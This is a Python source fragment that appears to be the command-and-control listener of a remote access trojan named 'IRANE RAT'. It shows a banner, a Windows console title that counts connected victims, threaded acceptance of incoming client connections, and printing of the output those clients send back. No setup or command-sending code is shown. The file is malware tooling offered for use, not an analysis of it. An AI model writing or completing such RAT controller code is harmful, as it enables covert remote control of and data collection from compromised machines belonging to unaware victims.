import  socket
import threading
import os
import ctypes
clients = {}
def logo():
    logo = """                                                
                                                
▀▀                                         ██   
██  ████▄  ▀▀█▄ ████▄ ▄█▀█▄   ████▄  ▀▀█▄ ▀██▀▀ 
██  ██ ▀▀ ▄█▀██ ██ ██ ██▄█▀   ██ ▀▀ ▄█▀██  ██   
██▄ ██    ▀█▄██ ██ ██ ▀█▄▄▄   ██    ▀█▄██  ██   
                                                
                                                """
    return logo

def handler_client(client_socket,addr):
    clients[addr] = client_socket
    ctypes.windll.kernel32.SetConsoleTitleW(f"IRANE RAT | CONNECTED CLIENT:{len(clients)}")

    while True:
        try:
            response = client_socket.recv(4096).decode()
            if not response:
                break
            print(f"{addr[0]} OUTPUT :{response}")
        except (ConnectionResetError,BrokenPipeError):
            break
    print(f"{addr[0]} disconnected")
    client_socket.close()
    del clients[addr]

def accept_client(server):
    while True:
        client_socket,addr = server.accept()
        threading.Thread(target=handler_client,args=(client_socket,addr),daemon=True).start()
